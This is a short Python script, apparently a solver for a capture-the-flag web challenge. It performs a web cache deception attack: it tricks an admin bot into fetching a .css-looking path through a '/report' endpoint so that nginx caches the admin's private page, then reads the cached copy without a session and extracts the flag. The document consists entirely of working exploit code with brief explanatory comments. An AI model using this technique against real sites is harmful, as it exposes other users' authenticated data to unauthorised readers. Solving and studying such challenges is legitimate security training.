import sys, re, secrets, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/') + '/'
internal = sys.argv[2] if len(sys.argv) > 2 else 'http://nginx:3000/'
path = 'render/en%s.css' % secrets.token_hex(6)
# bot (logged in as admin w/ FLAG) fetches a .css-looking path -> nginx caches the rendered secret page
data = urllib.parse.urlencode({'url': internal + path}).encode()
print(urllib.request.urlopen(base + 'report', data).read().decode(), file=sys.stderr)
# anyone can now read the cached response without a session
body = urllib.request.urlopen(base + path).read().decode()
m = re.search(r'Alpaca\{[^}]*\}', body)
print(m.group(0) if m else body, file=sys.stderr)
